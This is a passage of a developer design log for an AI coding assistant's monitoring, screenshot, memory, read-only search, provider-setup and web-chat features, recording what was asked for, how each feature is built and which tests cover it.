  descendant; deleting a group moves its children up (shared ones re-shared). A folder's colour and counts are its whole subtree **unfiltered** (`groupedSections`' `everything` map, Fire Code 0.168.0 - it used the tab/search-filtered lists, so the Team tab dropped feeds' counts); only the opened group's tiles follow the filters. Members gathered by
  `groupAllMembers`; crumbs and Esc/Backspace go up one level (`groupUp`).
- **Setup export** carries feeds and local groups (`SetupFile.alert_feeds`); import adds only names not here.
- **Scale, history, sharing, timestamps** (Fire Code 0.153.0, asked for: "even when there are 10000 alerts in one day";
  "local history of alerts using local qdrant ... configurable"; sharing "on selection basis"; "no need to acknowledge
  good or information statuses").
  - **Scale**: `KEEP_ALERTS` 50,000, `TEXT_KEPT` 800 chars per alert (`full_text` reads the HTML file for the agent). The
    feed file is written by a background thread (`spawn_writer`, newest copy per feed); `prune_html` at most every 10
    minutes; `data_ref` borrows. The window gets **`feedPatch`** (changed alerts, removed keys, header) from every op and
    poll - `merge_counting` returns added and removed - never the whole feed again; `alert_view` is lean (text cut to
    300). States are worked out client-side (`stateOf`, refreshed every 30 s), so a patch never carries a stale state.
    The list draws `BATCH` (300) rows and more on scroll (`drawRows`, `drawUntil` for a far selection); search is
    debounced past 2,000 alerts. **Op names must start with `feed` or `group`** to reach `feed_op` (`feedsShare`).
  - **Only problems wait**: `Level::needs_attention` (purple and up). `alert_state` returns `info` for the rest, before
    ack/snooze; feed `ack`/`snooze` skip them; monitor grids offer Acknowledge and row snooze only for problems.
  - **Row acks follow the row's content**: `Ack.fingerprint` = `row_fingerprint(row, rule_index)` (non-numeric cell
    texts, numbers and number-only text left out); `Ack::holds(level, fingerprint, now)` - a different fingerprint is a
    new alert. Absent fingerprint (older acks) or an empty one asked about holds as before.
  - ~~History in a vector store~~ (0.153.0) - **removed in 0.156.0**, see the next bullet.
  - **Sharing feeds**: kind `feed` documents `feed:<name>` in the team history index (`saveFeed`/`feeds`/`removeFeed`,
    `prune` never deletes them), `storeId` and `history.storeId` blanked. `feedsShare {names}` shares the ticked and takes
    back **only what this computer shared** (a colleague's feed added here is not withdrawn); `feedsAddTeam {names,
    storeId}`. Dialog `teamFeedsDialog` (dashboard team button). Team feeds read with groups.
- **The index is the history; actions, search, a codebase and an agent per feed** (VS Code 0.275.0, host 0.255.0, Fire Code
  0.156.0, Fire Open Code 0.3.32; asked for: "we don't need local qdrant for history, as all the alerts are in opensearch
  already"; "track snoozing or dismissing ... in opensearch ... who did that action (user name with his user id in
  parenthesis), also action time and also related comment"; "a default codebase to start this conversation"; "agentic
  monitoring ... default can be dismiss information and success messages with agentic comment").
  - **Past alerts** (`alertFeed.ts` `pastFromFeed`, executor `alertFeed` op `past`, `Pending::FeedPast`): asked of the
    feed's own index when an alert is opened - same = `match_phrase` on the title fields (the named one, else the usual
    names plus the message field) and the source fields, before the alert's time, not its own id; alike = `multi_match`
    75% minus the same. Kept as `Alert.past`. The vector-store history (`alertHistory.ts`, `FeedHistory`, `searchStores`,
    `alerts::signature`) is deleted; an old feed's `history` key is ignored on load.
  - **Actions** (`history.ts` `recordAlertActions` / `alertActions` / `searchAlertActions`, store ops `recordActions` /
    `actions`): `kind: action` documents in the team monitoring index, created once under random ids, indexed fields
    `action actor actorName comment doc alertTitle alertSource alertSeverity alertAt agent` (added to existing indexes by
    `PUT _mapping`), never pruned. **Who is filled by the executor** (`alertActor`: directory display name, else
    `identity.owner` when it is not the id, as "Name (id)"; the id is `windowsUserId()`). Rust records ack/unack/snooze/
    unsnooze/dismiss/restore (`action_word`, `record_actions`, only with `team_ready`), reads each feed's actions every
    60 s from a cursor (`actions_read`, `alerts::add_action`, 20 per alert) and **shows** colleagues' actions - it never
    applies them to this person's state. Dismiss takes an optional `comment` (the window's reason picker).
  - **Search** (`searchAlertFeed`, executor op `search`, bridge `searchAlerts`): the feed index with words
    (`simple_query_string`), severities, sources, time; with action filters, the team index first and its doc ids as an
    `ids` filter. Results carry their actions; Rust adds `key` and `local`. The window's search dialog (`#a-find`) opens a
    local alert or shows an older one's message as text (`DOMParser`, never HTML).
  - **`Feed.codebase`**: chat/createSkill use args, else it, else the first; blanked when shared or added from the team.
  - **`Feed.agent`** (`FeedAgent {enabled, profileId, model, prompt, levels}`, default prompt `DEFAULT_AGENT_PROMPT` in
    Rust, sent as `defaultAgentPrompt`; levels blue/green/grey): `run_agent` sends up to 20 alerts that arrived after
    `agent_since`, untriaged, at an allowed level, nobody having acted (`triaged` set when sent); executor `alertAgent`
    (`alertAgent.ts`: the user's prompt + a fixed reply format; `parseAlertDecisions` keeps only sent keys); Rust
    `apply_decisions` acts only at allowed levels on untouched alerts, keeps `agent_note` either way, records `agent: true`
    actions with the comment. Profiles listed from the executor config (`agent_profiles`). **Recovery and usual times**
    (`FeedAgent.resolve_problems`/`snooze_usual`, both on): each sent alert carries `earlier` (`open_earlier`: same source,
    problem level, last 24 h, up to 5) and, where a snooze is allowed, `usual` (`sameAlertTimes` over 14 days →
    `usualAtThisTime`, ±60 min of the UTC clock time); `allowed` says which actions Rust will apply (`agent_allows`: a
    problem outside `levels` may only be snoozed or kept). The agent answers `resolves` (earlier keys) and `minutes`; with a
    decision model each resolve and snooze is a yes/no (`resolvedQuestion`/`usualQuestion`: both alerts' full text, the
    day-by-day times, the proposal and reason) and only a yes at `loopThreshold` stands - an unconfirmed snooze becomes keep.
    `FeedAgent.skill` (shared with the feed): the host reads that skill and puts it between the instructions and
    `REPLY_FORMAT`; a skill not found here is an error the window shows, never a silent run without it.
    `FeedAgent.tools` (each person's own; blanked when shared, with `toolsChosen`): with any, `alertAgentDecide` runs
    `runAgentTurn` over `registryForSchedule(all, {allowedTools: tools})` with `ScheduledApprovalGate` - exactly a
    scheduled run's boundary - 15 steps, 5 minutes, and reads the decisions from `attempt_completion`
    (`answerFromConversation`). `agentTools` lists `filterToolsForSchedule` of every tool, marking `scheduled` (in any
    schedule's `allowedTools`) - the dialog ticks those first - and `always`.
    `Feed.shared_actions` / `shared_agent_actions` (shared with the feed, off): `actions_read` applies each newly read
    colleague action through `apply_shared_action` (pure, tested), oldest first, skipping this person's own (`FeedState.me`,
    from `recordActions`' answer). Export/import of monitoring: `monitoring_share.rs` (`fire-code-monitoring` v1, each
    part ticked both ways; settings only `SETTINGS_KEYS`; feeds through `feed_for_file`/`merge_feed`; monitors written
    `create_new` into the personal skills folder and approved like any arrival).
    An agent's action is recorded with `by` = `"<Name>'s agent (<id>)"` (`alertActor().agentBy`, the user running
    that Fire Code), `byId` the owner, `agent: true`; older records are shown the same way by `actorName` in alerts.js.
    Shared feeds carry the prompt
    with `enabled` false and no profile.
- **The same alert, smart tools, and the decision model for every agent decision** (VS Code 0.276.0, host 0.256.0, Fire Code
  0.158.0, Fire Open Code 0.3.34; asked for: "smart tools so that agent can do smart agentic monitoring or investigation",
  "how it identifies if it is same alert", "local qdrant ... by meaning", "make sure agent uses decision model if configured
  for all the decisions", and help that guides the setup). **Identity** (`monitoring/alertIdentity.ts`, Rust
  `alerts::normalise_title`/`signature`): a feed's `keyField` value, else `t:<source>|<normalised title>` - lower case; GUIDs,
  long hex, dates, times and standalone numbers replaced, words never; `NORMALISE_CASES` is pinned in both (the TS test
  reads alerts.rs). `pastFromFeed` reads up to 500 candidates and post-filters by signature; alike = stable words grouped into
  `kinds`. **Meanings cache** (`alertMeanings.ts`, Feed `meanings`/`meaningsStore`, each person's own, blanked when shared or
  exported): one embedding per signature in `light-code-alert-meanings-<feed>`, filled on poll plus a 30-day backfill.
  **Analysis and tools** (`alertAnalysis.ts`, `alertTools.ts`, offload family "Alert feeds"): investigate/history/stats/
  context/incidents/search read through `AlertAccess`; chats get the feeds by the agent op `alertFeeds`, act through
  `alertDescribe`/`alertAct` (`alert_action`: edit, `ALWAYS_ASK_TOOLS`, `NEVER_AVAILABLE_TO_SCHEDULES`; recorded as the
  user). The monitoring agent always gets the read tools (inside the scheduled-run gate) and an `AlertHistoryBrief` per
  alert (precedents by `alertSignature`, overrides = an agent action a person reversed within 7 days). **Decision model**:
  "same problem" for every alert (2 candidates for a problem, 1 otherwise); every dismiss/acknowledge at any level
  (`leaveAlertQuestion`), snooze and recovery confirmed at `loopThreshold`, else kept with the reason; "keep" is not asked.
  The help topic opens with a numbered "what you need" list (required vs optional, why, what works without).

- **Asking the monitoring agent about an alert** (Fire Code 0.188.0, host 0.278.0, Fire Open Code 0.3.64; asked for after a job's
  success did not clear its failure). Op `agentReview` (`Pending::FeedReview`) sends `review {mode, question, thread}`: `check` is
  applied by `apply_review` (`review_allows`: a problem may be dismissed while `resolve_problems` is on), `why` answers
  `{ answer }` and changes nothing. `alerts::agent_facts` is the recorded reason, shown before the model answers. **Causes fixed**:
  `open_earlier` ranks by `About::score` (source, mapped key, a job or host named in both titles; was the five newest of one
  source); `person_acted` ignores agents' own actions; `agent_again` re-sends a success whose failure was indexed later;
  `agent_again_later` retries (3 tries, 2 min) what was marked `triaged` with no decision; the wait is 420 s (was 180 with a
  5-minute agent); and `controlChannel.ts` dropped `feedName`, `feeds` and `team`, so the agent never had its alert tools.
- **Alert times are local, the zone named by Windows' region** (Fire Code 0.163-0.165; reported: HKT showed as CST).
  The index keeps UTC (a zone-less time is read as UTC). `monitoring/localTime.ts` and `ui/alerts.js` share one rule
  and one `ZONE_NAMES` table (a test holds them equal): Rust `system::home_region()` (`GetUserDefaultGeoName`) reaches
  hosts as `LIGHT_CODE_REGION` and the window as `region`; the region's zones (`Intl.Locale(...).getTimeZones()`) at the
  offset in use pick the zone (this computer's when listed), named in `en-<region>` first, then other English locales,
  then `ZONE_NAMES`, then "GMT+8". No country list - do not add one back. Outside Fire Code there is no region, so the
  machine's own zone is named.
- **Fire Open Code shares Fire Code's monitoring setup** (Fire Code 0.166.0; asked: "keep them in sync"). `monitor::setup_root`
  is Fire Code's `monitoring` folder when `edition::fire_code_root()` is set: `settings.json`, `state.json` (approvals,
  pauses, notification choices, row acks) and `alert-feeds.json` (feeds, groups) live there (`Store.setup`,
  `AlertStore.setup`); results, history and each feed's alerts stay each app's own (`root`). `reload_shared_setup` (top of
  `monitor_tick`, before the enabled check) stats the three files and adopts changed contents. `adopt_own_setup` /
  `adopt_own_feeds` merge what Fire Open Code had alone, once (marker files). Codebase ids are Fire Code's in the shared
  setup (`State::shared_id`, lookups `shared_project`; every codebase list sent to monitoring UIs uses them). While Fire
  Code runs (`system::instance_running`, its single-instance mutex) Fire Open Code does not notify or run the monitoring
  agent (`fire_code_does_the_telling`).
- **Colleagues' shared feeds are on their dashboard** (reported: not visible): `teamFeedsBanner` (Add… opens
  `teamFeedsDialog(names)` ticked; Not now in localStorage) and a count on the team button. **The alert pane folds**
  (Fire Code 0.169.0): `detailSection` in alerts.js - Explanation, Fields, Who acted, Before, Message (`data-section`),
  bodies kept in the DOM when folded (the frame is not reloaded), state in localStorage `alerts-section-<id>`, Before and
  Fields folded at first; CSS: the open message is `flex: 1 1 0`, other open parts capped at 38% beside it (`:has`), all
  open parts share the height when it is folded; "Only this" (`sectionAlone`, or a double-click) folds the rest. The window's body is pinned to
  the last grid row (`.a-app > .a-body { grid-row: 5 }`): a hidden bulk bar takes no row, which left the message frame and the
  tile drawer half height. List divider `#a-split` (`--a-list-w`, localStorage `alerts-list-width`).
- **A feed's Notify level includes information and all clear** (Fire Code 0.179.0; reported: "All clear and worse" sent
  nothing for them). `alert_state` calls them "info", never "open", and `announce_feed` told only of open ones;
  `alerts::tells` and `Settings::mode_from` own it now - a level below amber that is named is at least Silent, the feed's or
  monitor's own mode always wins. `read_from` re-reads five minutes (alerts indexed late were missed) and never starts past
  now. `Settings.notify_all_alerts` covers every feed (`telling_feed`) and monitor. `system::toast_text` drops characters XML forbids; "Send a test" (`testNotification`) names a Windows setting that is off.
- **A feed's tile names the alert its colour stands for** (Fire Code 0.177.0; reported: a success newer than open warnings
  was the text of the amber tile). `FeedData::worst_open` is `worst` in `feeds_view`; `newest` (`newest_shown`, never a hidden
  or dismissed one) is the tile's **Latest** line, in its own colour, when it is another alert. A success never closes a
  warning by itself - the monitoring agent's recovery (`resolve_problems`) or a person does.
- Tests: `alertFeed.test.ts`, `alerts.rs` tests, `setup.rs` round trip, `ui/dashboard.test.ts` (feed tiles, groups,
  arranging, the feed dialog's Test and save), `ui/alerts.test.ts` (filters, grouping, actions, no skill, right-click
  create skill), `apps/host/src/prepare.test.ts`. **Not verified against a live OpenSearch alert index or in a running
  Fire Code window.**

## 12by. How full the search connections are (VS Code 0.273.0, host 0.253.0, Fire Code 0.154.0, Fire Open Code 0.3.30)

Asked for: "an indicator to see how much space is used in configured OpenSearch and used/available, with special colour
font", and "how much space the local Qdrant is using". Settings → Search → **Storage** (`StorageUsageSection.tsx`,
self-contained; `requestStorageUsage` → `storageUsage`, `postStorageUsage` in the bridge).
- **OpenSearch** (`OpenSearchClient.storage`, read only like the rest of that client): `_cluster/stats` (nodes' fs total
  and available, index store size and count), else `_cat/allocation` summed per node (the UNASSIGNED row skipped), and
  `_cat/indices` for the five biggest (hidden ones left out) and the total when stats were refused. What could not be
  read is a `problems` line (`firstSentence`), never guessed. Every connection at once, 10 s each; local Qdrant entries
  are not asked.
- **Local Qdrant** (`platform/node/folderUsage.ts`): its folder (`runningStorageDir ?? storageDir`) walked by 8 walkers,
  stopping at 200,000 entries (`partial`, "at least"), plus `fs.statfs` for the drive. Nothing is started to measure it.
- Colour: `fullnessColour` - green below 75%, amber to 90%, red beyond (OpenSearch's own disk watermarks are 85/90/95%).
- Tests: `rag/opensearch/storage.test.ts`, `StorageUsageSection.test.tsx`, `apps/host/src/storageUsage.test.ts` (a stand-in
  cluster, one refusing; only GETs). **Not verified against a live cluster.**

## 12bz. Screenshots for tutorials (VS Code 0.274.0, host 0.254.0, Fire Code 0.155.0, Fire Open Code 0.3.31, fire-fs 1.9.0, JetBrains 0.4.84)

Asked for: "tools to take screenshots and to add markers on the screen grab ... for preparing tutorials ... a red outline
rectangle around the button". `packages/core/src/tools/screenshots.ts`, `apps/sun/native/src/screen.rs`.
- **`fire-fs screen`** (`screen.rs`, in the slim helper too): `windows` lists visible, uncloaked top-level windows;
  `capture` writes a PNG of a window (`PrintWindow` with `PW_RENDERFULLCONTENT` - WebView2 included, works when covered -
  cropped to DWM's extended frame bounds), the virtual screen or a region (`BitBlt` with `CAPTUREBLT`). Per-monitor DPI
  aware, so pixels and positions agree. For a window, **UI Automation** (`windows` crate `Win32_UI_Accessibility`,
  `FindAllBuildCache` over the descendants: name or help text, localized role, bounding box, automation id; off-screen
  and nameless left out, 1500 kept) gives each named control's box in picture pixels. Chromium builds its accessibility
  tree on first request, so a near-empty answer is asked again (up to three times, 600 ms apart). Its own PNG writer
  (flate2, per-row None/Sub/Up filter chosen by sum of absolute values, own CRC). `pick_window`: an exact title first,
  else the only one containing it; several refused with their titles. It never clicks or types.
- **`screen_capture`** (`edit` group: writes a file; preview names what is captured and where it is saved;
  `NEVER_AVAILABLE_TO_SCHEDULES`; offered only when the Windows helper reports `screen`, never with `--server`) saves
  the PNG and `<png>.elements.json` (`CaptureRecord`), and lists the controls, the ones a tutorial points at first.
  `look: true` returns the picture too.
- **`annotate_image`** (`edit`): box, circle, arrow, number, label, highlight, blur; `target` by name (`findTarget`: exact,
  then the only one containing it; `role:name`; a button preferred to the text inside it; the same box counted once;
  ambiguity refused with candidates), else x/y/width/height. Drawn as SVG over the embedded picture
  (`annotationSvg`); numbers and callouts placed where they overlap the fewest other controls and earlier markers
  (`choose`); `crop` around a control. PNG through the page's `rasterize` with **`scale: 1`** (new optional field;
  charts keep 2). Never writes over the screenshot.
- Tests: `screen.rs` (PNG round trip, window choice), `screenshots.test.ts`, and opt-in `screenshotsReal.test.ts`
  (`LC_SCREEN_HELPER`, `LC_SCREEN_WINDOW`, `LC_SCREEN_OUT`, `LC_SCREEN_TARGETS`) - run against a real Fire Code alert window:
  91 named controls read, boxes exactly on the buttons. The help topic is `tutorials` (an id of `screenshots` stems to
  "screenshot" and pulled the vision-model questions).

## 12ca. Walking our own screens, and pictures in the chat and in skills (VS Code 0.279.0, host 0.259.0, Fire Code 0.167.0, Fire Open Code 0.3.43, fire-fs 1.10.0)

Asked for: "tools for fire code or light code to click and traverse through its own buttons and tabs like rpa so that i
can capture pictures and annotate the same for tutorial purposes", the ability "to display images ... when a screen is
captured if it wants to show it to me", then "show images with in skills and ... add images to the skills". The user's
choices when asked: **only Fire Code, Fire Open Code and VS Code windows** ("i just need to build tutorial about firecode
or light code" - general RPA was put to them and declined); **ask per action, Always allow available**; **a real mouse
click as a checked fallback**.

- **`fire-fs screen` actions `controls` and `act`** (`screen.rs`; capability `screenAct`, so an older helper is never
  offered the tools). `allowed_process` compares the window's **executable name**, never the title (a title is whatever a
  page says) - fire-code, fire-opencode, fire-open-code, code, code - insiders; anything else is refused by name.
  `pick_window` now refuses **two windows with the very same title** (it took the first): a second Fire Code with
  the same title would otherwise have been clicked in silently - this affects `screen_capture` too.
  `choose_control` (pure, tested): exact name then containing, `role` narrows, `index` counts top to bottom, a button
  preferred to the text inside it, several left refused with candidates. Act: UI Automation first (Invoke, Toggle,
  SelectionItem, ExpandCollapse, a non-empty default action); the mouse only when none applies or click/rightClick/hover
  is asked, after `to_front` (AttachThreadInput, **never a synthesised Alt** - in VS Code a lone Alt focuses the menu bar),
  `WindowFromPoint` belonging to the window, and `ElementFromPoint` being the control or inside it (RawViewWalker up to
  40 levels, CompareElements). The pointer goes back after a click. `dry` returns the chosen control without acting, for
  the approval. **Nothing is ever typed** - no text action exists.
- **`ui_controls`** (read) and **`ui_action`** (command; preview = the window and control the helper found, by the same
  rule - invariant 8) in `tools/uiAction.ts`; offered where the Windows helper reports `screenAct`, never `--server`;
  both in `NEVER_AVAILABLE_TO_SCHEDULES`; offload family "Screenshots for tutorials". Verified: 209 controls read from a
  real VS Code window, Notepad refused by name. **Not verified clicking a live Fire Code** (the only running one was the
  user's).
- **Pictures in the chat** are a transcript entry `image` (`ShownImage`: `src` = a path or a `data:` URI, `caption`,
  `skill`), derived like a chart so a reopened chat shows them: a successful `show_image` call (`shownImagesFromToolCall`,
  through the dispatcher - **one owner**, used by the live path and `toTranscript`), and the loop's `[Images returned by
  ...]` user message (`TOOL_IMAGES_PREFIX`/`toolImagesSource`, which now becomes pictures labelled with the tool, not a
  user bubble). A user message keeps its attached pictures (`images` on the text entry). Live: `show_image`'s pictures
  replace its tool block (`callId`); a tool's `result.images` are posted after its result.
- **A picture on disk is read when drawn** (`requestLocalImage` -> `localImage` with a `data:` URI, the one image source
  every host's page policy allows). `locateShownImage` is the one rule for the tool and the host: an image type, 25 MB,
  `resolveToolPath` with the turn's read roots (skills, tools, siblings, drops, mail), the deny list, Fire Code's reach;
  **nothing is asked** - the page cannot prompt. A path the user allowed once for `show_image` is remembered for the
  session (`shownImagePaths`). A skill's picture is resolved in that skill's folder only (`requestPathAccess`/`reach`
  removed). **A web address is never fetched** (invariant 4): the UI shows its alt text. Markdown gains `{kind:'image'}`
  (`![alt](src)`, `<path with spaces>`, an optional title), the last regex alternative so no group moved; Confluence
  writes its alt text. UI: `images/localImages.tsx` (one cache per page, `LocalImage`, `Lightbox`, `SkillPictures`).
- **Pictures in skills**: `addImagesToSkill` (`skills/tools.ts`) - the save or personal folder only (a bucket's or the team
  repository's copy is refused by name), never under owners' review or a shared server's review (both carry text only),
  a flat `name.md` becomes `name/SKILL.md`, the frontmatter kept, `appendSkillImages`, `stampRevision`, `onSaved` (bucket
  publish). Used by the **`add_skill_images`** tool (edit, `ALWAYS_ASK_TOOLS`, `NEVER_AVAILABLE_TO_SCHEDULES`, diff
  preview) and by Settings -> Skills -> Add pictures (`addSkillImages`: bytes staged in the dropped-files folder, then the
  registered tool is executed - the user's click is the approval). Preview: `requestSkillBody` -> `skillBody`, drawn with
  `MarkdownView` inside `SkillPictures`. `annotateRead` tells the model which pictures a skill it read has.
- **Found while doing it**: `history/transcript.ts` and `markdown/parse.ts` were CRLF in the working tree while HEAD is LF,
  so search strings silently missed; both are LF again. Assert every scripted replacement.
- Tests: `screen.rs` (allowed programs, choosing a control), `tools/showImage.test.ts`, `markdown/imageInline.test.ts`,
  `ui/images/localImages.test.tsx`, `apps/host/src/localImage.test.ts` (a running host: workspace picture read, outside
  refused, a skill's picture, `..` out of a skill refused).

## 12cb. The agent learns, and is reminded at the right time (VS Code 0.282.0, host 0.262.0, Fire Code 0.171.0, Fire Open Code 0.3.47)

Asked for: agent-only tools to learn - "user corrections or key informations given by users" - stored with embeddings
in the local Qdrant if OpenSearch is not set up, OpenSearch if it is, and searched whenever the agent answers; then "it
only works well, if agent is being reminded at the right time, so fit in the step at right time based on user
question". The user's choices: **on once an embedder is set**, a Settings switch to turn it off (the §3 exception);
**the agent picks the scope** (codebase or everywhere), searches cover both; **one memory** with the Anti
Hallucinator's (§12bf); **no prompt**, shown in the chat with Undo.

- **The files are the record** (`memory/store.ts`): the codebase's `memoryPath` and `everywhereMemoryPath`
  (`<personalDir ?? storageDir>/memory/everywhere.json`, one per Windows user). Entries gain `by: 'agent'`; the panel and
  protocol carry `scope`. `memory/learnings.ts` `LearningMemory` is the one owner: learn (replacements first, so a
  correction worded like the old one is not "already kept"; never one `by: 'you'`), forget, recall, entries.
- **The index is rebuilt from them** (`memory/learningIndex.ts`): one collection per person,
  `light-code-learnings-<owner>`, `project` = the codebase key (`c-<sha of the memory file>`) or `everywhere`, filtered in
  the engine; only changed texts embedded (manifest beside the everywhere file); gone ones removed only within the
  projects synced. Store: `learnings.storeId`, else the first OpenSearch, else the local Qdrant (`LOCAL_QDRANT_ID`,
  started by `vectorStoreConnectionFor`), else any connection (`learningIndexFor` in the bridge). Scores become cosine
  (`cosineOf`) so one threshold holds on every store. **A sync in flight is always waited for** - the first version
  returned early and dropped a change made while one ran (found by `learnings.test.ts`). `learnings` is user-scope only
  and NEVER_SHARED (it names a store a repository could otherwise point the memory at).
- **Tools** (`tools/learn.ts`): `learn` and `recall`, group `always`, registered while the memory is on
  (`cachedMemoryOn`, fixed per turn - §12). Refs `c-<id>` / `e-<id>`.
- **Reminders** (`memory/reminders.ts` `LearningReminders`): at the **message** (appended beside Picks), at each **step**
  (`RunAgentTurnOptions.reminderForStep`, put in front of the result so truncation never cuts it) and at each **search**
  (a tool with `query`). Meaning where indexed (a step only for failures, commands and edits - an embedding per step
  otherwise), plus words (stop words include "repository", "codebase", "user": they diluted every match). Thresholds lean
  to silence; once per user message each. **The remembered guidance suppresses only the message's repeat** - the first
  version suppressed step reminders too, so a small memory (all of it in the instructions) never reminded at a step.
- **Chat**: `learnedFromToolCall` (transcript, through the dispatcher) gives a `learned` entry; live `learned` replaces the
  tool block by `callId`; `undoLearning` -> `learningUndone`. `MessageList` `LearnedLine`.
- Tests: `memory/learnings.test.ts`, `ui/Learned.test.tsx`, `apps/host/src/learningMemory.test.ts` (a running host:
  learned unasked, reminded at the next chat's `npm install`, undone). **Not verified against a live embedder or the real
  local Qdrant** - the index against a fake store.

## 12cc. Read-only OpenSearch connections (VS Code 0.287.0, host 0.268.0, Fire Code 0.175.0, Fire Open Code 0.3.51)

Asked for: OpenSearch connections "which can only be used for reference and querying but no changes or updates should be
able to made to it". `rag/readOnlyStore.ts`; `readOnly` on a `vectorStores` entry, a tick box for OpenSearch only.

- **The promise is `readOnlyGuard`**, around the HTTP client a connection is reached with: GET, HEAD and the backend's own
  query POSTs pass, anything else is `ReadOnlyStoreError` before it is sent, asked afresh at each write. **In the bridge every
  client of a connection is built with `storeHttp(store, id)`, never `httpClient`** - `readOnlyStore.test.ts` reads
  `bridge.ts` for it. The factory guards too. `http_request` refuses a write to that host (`readOnlyHostRefusal`).
  Commands and Python tools are not covered; the help says to use a read-only account as well.
- **Nothing chooses one**: `writableStores` / `writableOpenSearch` own every "which store do we keep this in" (five copies of
  that expression before). Never active: saving clears `activeVectorStoreId`, the host refuses to set it, and `resolveSearch`
  answers undefined for one.
- **The assistant searches it always**: `search_opensearch` takes a list of `OpenSearchTarget`s - the active one, then
  `referenceSearch` - with a `connection` parameter only when there are several, so one connection's tool is unchanged.
- **`readOnlyStoreIds` is a deliberate second copy**, top level, because an older window saving anything drops an unknown field
  *inside* a connection - which would quietly make it writable. `ConfigManager.saveNow` writes it, `parseConfig` applies it.
- Fire Code: feeds may read from one; team history and meanings caches may not (`read_only_ids`).

## 12cd. A provider and model for one chat (VS Code 0.288.0, host 0.271.0, Fire Code 0.181.0, Fire Open Code 0.3.57)

Asked for: "use a certain model and provider only in a certain chat" - the choice under the message box is in the config
every chat shares. **This chat only** (Composer) sends `setChatModel`; `ChatModel` (providers/seat.ts) is kept on the task
and in the pending file, like Picks: adopted by `adoptSteering`, kept by "+" in the chat, a handoff and a scheduled run;
not carried to a new Fire Code tab. **`activeProfileHere(config)` is the one read of "the model this chat uses" in
bridge.ts; `resolveActiveProfile` is the shared one** - calling it for anything the chat does ignores the chat's choice.
The shared config is never written for it: Images and Thinking go to `ModelChoiceStore` alone and are applied from there.
The `profiles` message keeps the saved profiles (the Providers form edits them) and carries `chatModel` beside them.
`apps/host/src/chatModel.test.ts` runs two hosts on one config. Fire Open Code's own picker (`openCode.profileId`) is unchanged.

## 12ce. Mutual TLS from Settings → Network, a gateway's own addresses, a provider set up from a wiki (VS Code 0.289.0, host 0.272.0, Fire Code 0.182.0, Fire Open Code 0.3.58)

Reported: a provider with mutual TLS and a token "is not respecting the certificate config added under network tab"; its
gateway lists models at a URL of its own; and "can I supply the wiki to agent so that it can configure it".

- **`mtlsIdentity`** (`providers/auth/factory.ts`) is the one answer to whose client certificate an `apigeeMtls` profile
  presents: its own, else the global `tls` block's, else `client.crt`/`client.key` in the certificate directory. Before, the
  middle one was skipped and the token request, which uses `createCertLoader` alone, ignored the global CA and
  `rejectUnauthorized` too. That loader now answers for identity and trust, so `createAuthStrategy` does not wrap it again
  (wrapping could mix one source's certificate with another's PFX). `networkCertificate.test.ts` runs a real TLS server that
  refuses callers without the certificate.
- **`ProviderProfile.endpoints`** (`providers/endpoints.ts`): `chatUrl`, `modelsUrl` (a whole URL or a `/path` on the base URL),
  `modelsList`, `modelId`, `extraBody` (never the conversation, tools or streaming). **Build a chat or model-list address with
  `chatUrlFor` / `modelsUrlFor`, never from the base URL.** The Rust processes and OpenCode add the chat path themselves:
  `plainBaseUrl` gives them one or undefined - then specialists run in-process, and the observers and OpenCode say why not.
- **`setup_provider` / `test_provider_setup`** (`tools/providerSetup.ts`), the `modelSetup.ts` and `devops_setup` rules: always asks,
  never scheduled, absent with `--server`, secrets typed into a password box after approval, saved through `saveProfileInput`
  (the panel's save). The test tool is `read`, so it sends credentials **only to hosts the profile is already saved with** - the
  addresses come from a model reading a document.
- **Saved unfinished, finished by the agent** (asked for: "I setup few things and partially save it, whatever broken agent should
  be able to fix it by following wiki"). `providerDrafts` is a top-level key of its own, **never an incomplete entry in
  `profiles`**: every reader of `profiles` relies on an address and a model, and an older window would refuse the whole file.
  `saveProfileInput` files it there only with `unfinished: true`, only while something is missing, and never for a provider
  that is already finished; completing it moves it, same id, so its secrets stay. `ProviderFix.tsx` puts the request in the chat.
  A refused save is `profileSaveProblem`, shown in the form, which now stays open until the host has saved.
- **Two older faults found on the way**: `buildAuthFromInput` stored a header row's own pointer as its value, so opening a saved
  header provider (which loads its models) destroyed the credential; and a panel save dropped `headers`, `maxTokens`,
  `temperature` and `topP`. `apps/host/src/providerSave.test.ts`.
- **Not verified against the office gateway.**

## 12cf. The web chat driving a chat (VS Code 0.290.0, host 0.273.0, Fire Code 0.183.0, Fire Open Code 0.3.59)

Asked for: "i want to be able to use it as coding assistant, instead of just consultant". `webchat/driver.ts`.

- **A `HostLanguageModels` on a `vscode-lm` profile with base URL `vscode://web-chat`** (`isWebChatProfile`), not a wire format of its own:
  an older window refuses the whole shared config over an unknown one. `HostModelSources` (`copilot`, `webChat`) is what
  `createChatProvider` takes now; pass the bridge's `hostModelSources`, never `services.languageModels`.
- **Every step is one message holding everything**, since a web chat has no roles, tools or reliable memory. Parts are headed with a
  random word made per message, so a file cannot pose as the user. Calls are `<tool_call name><param name>` with **raw text values,
  typed by the tool's schema** (a JSON file's content stays text). A call cut off part way runs nothing.
- **The press of "Use it as this chat's model" replaces the per-question approval** of `ask_web_chat` (which is absent while it drives);
  the panel says all is sent. guard.ts's rules still run before every step. It sets this chat's model only.
- `StreamChunk` gained `waiting`, so minutes of thinking are not a stalled stream.
- **Test as a coding assistant** (`codingTest.ts`) learns two things kept in web-chat.json: `freshIds` (conversation ids in the captured body
  renewed at every question, `fresh.ts`) and `maxChars` (caps the window). Through the chat window, `fresh` reopens the page first.
- **Attachments** (`filesForStep`, asked for: "It should accept any attachment"): the pictures and dropped files of the work in hand (from the
  last message sent while the assistant was idle) go with **every** step, since each is a new conversation, plus what the model
  asked for with `view_files` (read group, only while driving). Files force the chat window. Refused by the page: the step
  goes on without them, starting with "Not attached", and they are not tried again. `supportsVision` is true on its profile.
- **Words before a call are thinking** (VS Code 0.291.0, host 0.274.0, Fire Code 0.184.0, Fire Open Code 0.3.60; reported: "lot of
  informational message"). A reply under 600 characters is held back while tools are offered; one already shown is taken back
  with the chunk `textWasReasoning`. `splitReply` (answer.ts) sets events labelled progress/thinking apart when they share the
  answer's field - progress only when what is left is plainly a whole answer, since some chats send the answer that way.
- **Thinking written into the answer itself** (VS Code 0.292.0, host 0.275.0, Fire Code 0.185.0, Fire Open Code 0.3.61; reported again:
  "assessing requirements, validating logic, etc part of main response message"). `narration.ts` `splitNarration`: at the start of a
  reply only, marked headings naming an activity with first-person text under them, or two or more bare status lines (one if it ends
  in dots). Applied in `splitReply`, `splitThinking` and to text read off the screen. `statusesFirst` does it per event, whatever the label.
